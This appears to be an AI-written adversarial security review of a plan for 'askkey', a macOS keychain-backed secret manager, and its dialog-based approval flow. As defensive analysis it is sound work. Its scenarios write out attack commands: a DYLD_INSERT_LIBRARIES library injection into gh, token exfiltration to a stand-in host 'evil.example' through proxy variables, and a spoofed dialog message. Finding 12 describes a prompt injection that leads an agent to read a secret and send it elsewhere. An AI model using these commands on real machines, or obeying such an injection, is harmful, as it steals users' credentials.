> Review of the `add-secret-cli` plan by `anthropic/claude-fable-5.2`, 2026-12-07.
> It describes the plan before the changes that followed this review.
> Apple Watch approval was later accepted for the default policy.

# Adversarial review: add-secret-cli (askkey)

## Verdict

The storage approach is sound. Data-protection keychain items with `SecAccessControl` put the read check in macOS, and that removes the failures found in kctouch. The confidentiality of a stored value does not depend on askkey code, provided that every item is created with the access control.

The weak part is `exec` and the wording of the guarantee. The plan says "informed approval". The dialog for `exec` cannot inform the user, because the caller controls the environment, the working directory, and the files that the program loads. Findings 1 to 3 need a change before implementation.

## Verification status

Sources read: `proposal.md`, `design.md`, `tasks.md`, the three specs, `docs/kctouch-review-notes.md`.

Each finding separates "verified" (with the source) from "inferred" (prior knowledge of Apple APIs, not tested here). The section "Checks run" at the end lists the commands. No Apple documentation was read online. No experiment touched the keychain, showed a dialog, or used a signing identity.

## Findings, high severity

### 1. `exec --env` accepts any variable name, which defeats the `DYLD_*` removal

- Problem: The spec removes `DYLD_*` variables from the inherited environment. It does not restrict the `VAR` part of `--env VAR=NAME`. `add` of a new name needs no approval, so a hostile process can store a value of its choice.
- Scenario: The attacker runs `printf /tmp/evil.dylib | askkey add notes`, then `askkey exec --env GH_TOKEN=github-token --env DYLD_INSERT_LIBRARIES=notes -- gh pr list`. The dialog names two secrets and a normal `gh` command. After approval, `gh` (Homebrew build, no hardened runtime) loads the attacker library with the token in its environment.
- Change: In `specs/secret-access/spec.md`, require that `VAR` matches `[A-Za-z_][A-Za-z0-9_]*`, does not start with `DYLD_`, and is not given two times. Apply the `DYLD_*` removal after the variables are set. Add a unit test in task 4.4.
- Confidence: High. Verified: the spec has no rule for `VAR`. Verified on this machine (macOS 27.2.1): `/opt/homebrew/bin/gh` is ad-hoc signed without the hardened runtime, and `DYLD_INSERT_LIBRARIES` loaded a test library into it.

### 2. A value given through `exec` is readable by every process of the same user

- Problem: The environment of a process is readable by other processes of the same user (`ps -E`, `sysctl KERN_PROCARGS2`). The design lists "protecting a value after release" as a non-goal, but the stated threat is exactly a same-user process, and the skill tells agents to prefer `exec`.
- Scenario: Malware polls the process list. The user runs one legitimate `askkey exec ... -- gh pr create` and approves. The malware reads `GH_TOKEN` from the environment of `gh`. No second dialog occurs.
- Change: State this limit in `proposal.md` (Why), `design.md` (Non-Goals) and the README task 4.6: askkey protects the value at rest, and each legitimate use exposes the value to same-user processes for the life of the child. In `specs/agent-guidance/spec.md`, do not present `exec` as the safe option; say that `exec` keeps the value out of the agent transcript, and nothing more. Do not add a new delivery mechanism in this change.
- Confidence: High. Verified on this machine: `sysctl KERN_PROCARGS2` and `ps -E` from an unrelated process returned the environment of a locally built child. The environment of an Apple platform binary (`/bin/sleep`) was not returned, so the exposure applies to third-party programs such as `gh`, `node`, and `aws`, which are the expected targets.

### 3. The `exec` dialog shows program and arguments, but the caller controls everything else

- Problem: The spec purpose says "informed approval". The dialog shows an absolute path and arguments. The caller also controls the inherited environment, the working directory, `PATH` for interpreters (`#!/usr/bin/env node`), and, in user-writable locations such as `/opt/homebrew/bin`, the file at that path. The file can be replaced between path resolution and `execve`.
- Scenario: `GH_HOST=evil.example HTTPS_PROXY=http://evil.example askkey exec --env GH_TOKEN=github-token -- gh api user`. The dialog is identical to a legitimate one. The token goes to the attacker host.
- Change: In `specs/secret-access/spec.md`, replace "informed approval" with the claim that holds: "no value is released without a user approval that names the secrets". Add a requirement that the dialog text and the README say that the program, arguments, and caller are not verified. In `design.md`, move "the dialog cannot prove what the program will do" from implied to explicit in Non-Goals. Keep the path and arguments in the dialog as a hint only.
- Confidence: High. This follows from the documents and from normal process behavior.

### 4. `.userPresence` probably accepts Apple Watch, which conflicts with "no remote approval"

- Problem: The design accepts Apple Watch approval if `.userPresence` offers it. The user decided against remote and iPhone approval. A watch approval is a double-click that is done without reading the Mac dialog. The larger risk is in the design step "evaluates the strictest policy": `LAPolicy.deviceOwnerAuthentication` is a different object from the access control of the item, and it can offer methods that the item does not name.
- Scenario: The user is away from the screen. Malware starts `askkey get`. The watch asks for approval and the user approves by habit.
- Change: In `design.md`, evaluate the access control of the item and not an `LAPolicy` (finding 6). In `tasks.md`, make "the watch is not offered for either policy" a go/no-go item in group 1, not a record-only item in 1.6. If `.userPresence` offers the watch, build the default policy from explicit flags (`.biometryAny`, `.or`, `.devicePasscode`).
- Confidence: Medium. Verified in `SecAccessControl.h` (macOS SDK): `kSecAccessControlUserPresence` is described as "biometry or Passcode", and the companion device is a separate flag, `kSecAccessControlCompanion`. Verified in `LAContext.h`: `LAPolicyDeviceOwnerAuthentication` is described as "biometry or user password". Inferred, and in conflict with those headers: Apple's online documentation for `deviceOwnerAuthentication` on macOS includes Apple Watch. Only the test in group 1 settles this.

### 5. Group 1 prototypes can become permanent signed binaries with access to release secrets

- Problem: The design says that an older signed build keeps access. Task 1.2 builds a "minimal signed app bundle" before approval for `rm` and replace exists, and the tasks do not say which identifier the bundle uses.
- Scenario: The prototype is signed with the `com.natesilva.askkey` group and stays in a build directory. Malware later runs it to add, replace, or delete release items without approval.
- Change: In `tasks.md` group 1, require a third, throwaway identifier and access group for all prototypes (for example `com.natesilva.askkey.spike`). Add a rule to `design.md`: nothing is signed with the release access group before group 4 is complete.
- Confidence: High for the gap. Reads stay protected by macOS in every case.

## Findings, medium severity

### 6. The evaluate-then-read sequence uses an `LAPolicy`, which is not bound to the item

- Problem: The design evaluates an `LAPolicy` chosen from a non-secret attribute, then reads with interaction disallowed. Nothing in the documents shows that an `evaluatePolicy` success satisfies the access control of a `.userPresence` or `.biometryCurrentSet` item. The attribute can also differ from the access control that macOS enforces.
- Scenario: The read returns `errSecInteractionNotAllowed` for every biometry-only item, or the policy attribute says "default" for an item that has a biometry-only access control. In both cases `get` fails after the user approved. The failure is closed, but the design must change late.
- Change: In `design.md`, read the `kSecAttrAccessControl` reference of each item with the attribute query (no dialog), then call `evaluateAccessControl(_:operation: .useItem, localizedReason:)` on the one context, then read with `kSecUseAuthenticationContext`. Keep the policy attribute for `list` output only. If task 1.4 shows that two different access controls need two dialogs, change the spec so that one invocation names secrets of one policy only. Do not add a workaround.
- Confidence: Medium. Verified in `LAContext.h`: `evaluateAccessControl:operation:localizedReason:reply:` exists with `LAAccessControlOperationUseItem`; `interactionNotAllowed` makes the keychain call fail with `errSecInteractionNotAllowed`; the `localizedReason` property is shown for a keychain operation that uses the context. Inferred: that the attribute query returns the access control object, and that one biometry evaluation satisfies both access controls.

### 7. Published builds cannot be revoked, and the plan has no rule that follows from this

- Problem: The design states that an older signed build keeps access, but draws only "little code" from it. An attacker can copy any old notarized build to the machine. A flaw in `exec`, dialog text, or the approval for `rm` and replace is then usable on every installation for as long as the access group exists.
- Scenario: Version 1.0 ships with finding 1. Version 1.1 corrects it. Malware carries the 1.0 bundle and uses it against the same items.
- Change: In `design.md`, add a risk entry: the only revocation is a new access group with a migration of the items. Add a go/no-go task before the first public release (a later change): a second review of `exec`, dialog construction, and approval code. No new code in this change.
- Confidence: High for the reasoning. Inferred: macOS does not compare versions for keychain access groups.

### 8. Dialog text: arguments and parent name are free text from the attacker

- Problem: Strict names protect only the name field. Arguments of `exec` are free text. "Control characters MUST be escaped" does not cover Unicode format characters (bidirectional overrides, zero-width characters) or look-alike letters. The spec does not fix the order of the fields or which field is shortened. The parent process name is chosen by the attacker and can be `launchd` after the parent exits.
- Scenario: `askkey exec --env X=prod-db -- /bin/echo "System Settings needs to verify your identity"` from a binary named `Finder`. Or 4000 characters of arguments, so that the shortened text no longer shows the secret names.
- Change: In `specs/secret-access/spec.md`: fixed order (operation, secret names, program path, arguments last); only arguments are shortened; every byte outside printable ASCII in arguments and path is escaped; secret names are ASCII only (also in `specs/secret-storage/spec.md`, which now says "letters, digits"). Remove the parent process from the dialog (see "Remove").
- Confidence: High for the gaps. Inferred: how the macOS 27 dialog wraps or cuts long text. Task 1.6 measures it; make the result an input to task 4.1.

### 9. The SSH scenario is probably not testable as written

- Problem: The spec requires status 69 "without waiting" in an SSH session. The plan does not say how askkey detects this case. `SSH_CONNECTION` is set by the caller and proves nothing. LocalAuthentication can also show the dialog on the console display for a process that was started over SSH when the same user has a graphical session.
- Scenario: A remote process causes dialogs on the screen of the user who is at the Mac, and the dialogs look local. Or the call blocks until the 60 second limit, and the scenario fails.
- Change: In `specs/secret-access/spec.md`, reword: askkey exits with 69 when the system reports that it cannot show the dialog (`LAError.notInteractive` or the related errors); otherwise the 60 second limit applies. Task 1.5 records the three cases: SSH with a console session of the same user, SSH without one, and `tmux` started locally then attached over SSH.
- Confidence: Low to medium. Inferred. Not tested, because the test shows a dialog.

### 10. The one place where askkey code decides confidentiality is `add`, and no requirement covers it

- Problem: macOS enforces the read check only if every item was created in the data-protection keychain with the access control. A code path in `add` or `add --replace` that omits `kSecUseDataProtectionKeychain` or the access control stores an unprotected item.
- Scenario: `SecAccessControlCreateWithFlags` returns an error for `--biometry-only` on a Mac without enrolled biometry, the code continues without the attribute, and the item is readable without approval.
- Change: In `specs/secret-storage/spec.md`, add: `add` MUST fail and store nothing if it cannot attach the access control; `--biometry-only` fails when no biometry is enrolled; every query names the data-protection keychain and one explicit access group. In `tasks.md` 3.2, add a test that the store type cannot build an add query without an access control (make it a non-optional parameter).
- Confidence: High for the gap. Inferred: the exact error behavior of the APIs.

### 11. Claims about delete and update are not in the go/no-go list

- Problem: The design depends on "macOS does not necessarily require presence" for replace and delete, and the spec depends on "the user can still delete" an invalidated biometry-only secret. Group 1 tests neither. Replace by `SecItemUpdate` can cause its own system dialog, which gives two dialogs.
- Scenario: `SecItemDelete` on an invalidated item fails, and the user cannot remove the secret with askkey.
- Change: In `tasks.md` group 1, add: verify `SecItemDelete` and `SecItemUpdate` on both policies with and without an evaluated context, and delete after an enrollment change (this needs the person from task 6.2, so move that check to group 1). In `design.md`, specify replace as delete then add after approval, and state that the old value is lost if the add fails.
- Confidence: Medium. Inferred: delete needs no authentication for these flags.

## Findings, low severity

### 12. The skill trains the user to approve, and `get` looks almost the same as `exec`

- Problem: The skill tells the agent to announce a dialog. A prompt injection can make the agent run `askkey get NAME` and send the output elsewhere, after the agent told the user to expect a dialog. A hostile process can also start its own `askkey get` at the moment that a legitimate `askkey exec` starts; the two dialogs differ only in the operation word.
- Change: In `specs/secret-access/spec.md`, the `get` dialog states the effect in plain words ("gives the value of NAME to the calling process"). In `specs/agent-guidance/spec.md`, the agent states the exact command and secret names to the user, and the skill says that a dialog the user did not expect must be refused.
- Confidence: High for the reasoning. No technical fix exists; this reduces the risk only.

### 13. Separation of development and release rests on build configuration only

- Problem: Profiles from the developer portal normally authorize `TEAMID.*` for `keychain-access-groups`. Both profiles then authorize both groups. The spec wording "with their configured entitlements" is correct, but the design text "each has its own access group and profile" suggests more.
- Scenario: A development build (debuggable, `get-task-allow`) is signed by mistake with the release group. Any same-user process can then attach to it and act inside the release group.
- Change: In `tasks.md` 1.1, record whether the profile value is a wildcard. In task 2.2, make the build task fail when a development build names the release group, and verify that the release entitlements contain no `get-task-allow`, no `com.apple.security.cs.allow-dyld-environment-variables`, and no `com.apple.security.cs.disable-library-validation`. Add those two entitlements to the spec requirement "resists code injection".
- Confidence: Medium. Inferred: the wildcard value, and that a profile-backed bundle runs through a symlink. Task 1.2 tests the symlink.

### 14. The test "`security` cannot read the item" passes for a trivial reason

- Problem: `security find-generic-password` searches file-based keychains. It does not find data-protection items of another access group at all. The test in tasks 1.2 and 6.1 cannot fail.
- Change: Keep it as a checklist item, but add to group 1 the test that can fail: a second signed binary with a different access group queries the same service and account and gets `errSecItemNotFound`; an attribute-only query from askkey returns no value data.
- Confidence: Medium. Inferred.

### 15. The install location is writable by the user

- Problem: A same-user process can replace `~/Applications/askkey.app` or the link in `PATH`. A replacement cannot read items, but it can capture the value that the user types into `askkey add`, and it can pass requests to the signed build while the user expects a dialog.
- Change: No fix in this change. State it in `design.md` Non-Goals next to the `PATH` entry and in the README task 4.6. Consider `/Applications` for the later packaging change.
- Confidence: High.

### 16. Names are readable by every process

- Problem: `list` needs no dialog, and status 66 confirms a name. Names are therefore public to same-user processes.
- Change: State in the README and in `add` help text that a name must not contain secret data. No code change.
- Confidence: High, from the spec.

## Contradictions and gaps

- `proposal.md` says the dialog names "every secret and the operation". `specs/secret-access/spec.md` adds the parent process. `design.md` says the user does not always know who asked. Choose one; see "Remove".
- `specs/secret-access/spec.md` says "informed approval". `design.md` says "approval". Use the design wording (finding 3).
- `exec` with several names: the spec defines "unknown name fails without a dialog" for `get` only. Require that all names are checked before the dialog for every command.
- No exit status is defined for: invalid name, name exists, program not found, empty value, and a biometry-only item that was invalidated. Assign 64 (usage) and one status for "exists" in `specs/secret-access/spec.md`, and add a scenario for the invalidated item on `get`.
- `specs/secret-storage/spec.md`: deletion of a biometry-only secret "accepts any enrolled fingerprint". No statement covers a Mac where Touch ID is not available (lid closed, no Touch ID keyboard). The user then cannot delete. State whether the password is accepted for delete. Replace of an invalidated secret is impossible under "satisfies the policy"; state that the user runs `rm` then `add`.
- `tasks.md` 6.1 puts the DYLD injection test on askkey at the end. It is a must item in the review notes. Move it to task 1.2, with the same prototype.
- `tasks.md` 1.5 has no stated detection method for SSH (finding 9). Task 1.6 records Apple Watch and the text limit, but both change the design, so they belong in the "stop if" range.
- `tasks.md` 4.5 implements approval for `rm` and replace after `add` exists (3.3). This order is acceptable only on the development group (finding 5).
- Scenario "Two invocations" and "No answer" need a person. Add them to task 6.2.

## Remove

- The parent process in the dialog. An attacker chooses the name, the value can be `launchd`, and it needs extra code in a binary that cannot be revoked. It also conflicts with the design statement about who asked.
- `get-task-allow` in development builds, unless a debugger session on keychain code is necessary. Without it, the two builds differ only in the access group.
- Nothing else. The library and executable split, the store protocol, and the four exit statuses each have a use in tests or for agents.

## Checks run

All on this machine, macOS 27.2.1, files only in the scratchpad.

- `SecAccessControl.h` and `LAContext.h` in the macOS SDK of Xcode: text quoted in findings 4 and 6.
- `procargs.c`: `sysctl KERN_PROCARGS2` on another process returned its environment for a local binary (`found=1`), not for `/bin/sleep` (`found=0`). `ps -E` gave the same result.
- `codesign -dv /opt/homebrew/bin/gh`: `flags=0x20002(adhoc,linker-signed)`, no team identifier.
- `DYLD_INSERT_LIBRARIES=probe.dylib gh --version`: the library constructor ran. The same variable on `/bin/ls` did not load the library.

Not tested, because the brief forbids dialogs, keychain changes, and signing: all LocalAuthentication and keychain behavior, profiles, the symlink path, SSH, and the dialog layout.
